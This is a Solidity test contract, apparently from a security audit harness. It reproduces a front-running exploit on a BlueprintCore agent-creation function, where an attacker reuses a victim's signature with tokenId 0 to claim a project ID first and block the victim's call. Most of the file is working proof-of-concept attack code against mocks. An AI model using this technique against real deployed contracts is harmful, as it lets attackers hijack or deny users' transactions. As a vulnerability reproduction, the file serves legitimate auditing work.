// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L10_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    bytes32 pid;
    string prop = "proposal";
    string url = "https://app.crestal.network";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        pid = bytes32(uint256(0x225));
        nft.mint(victim, 1); // victim owns token 1 only
    }

    function _victimSig() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _setup();
        bytes memory sig = _victimSig();

        // attacker front-runs with substituted tokenId 0 (dust regime)
        vm.startPrank(address(0xBAD));
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithSigWithNFT,
            (pid, prop, address(0), url, sig, 0)
        );
        bool ok = _bypass("substitutedTokenIdZero", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        // victim's intended call now DoS'd: projectId already taken
        vm.startPrank(victim);
        bytes memory vdata = abi.encodeCall(
            BlueprintCore.createAgentWithSigWithNFT,
            (pid, prop, address(0), url, sig, 1)
        );
        (bool okAfter,) = address(blueprint).call(vdata);
        vm.stopPrank();
        assertFalse(okAfter, "victim call unexpectedly succeeded");
    }
}
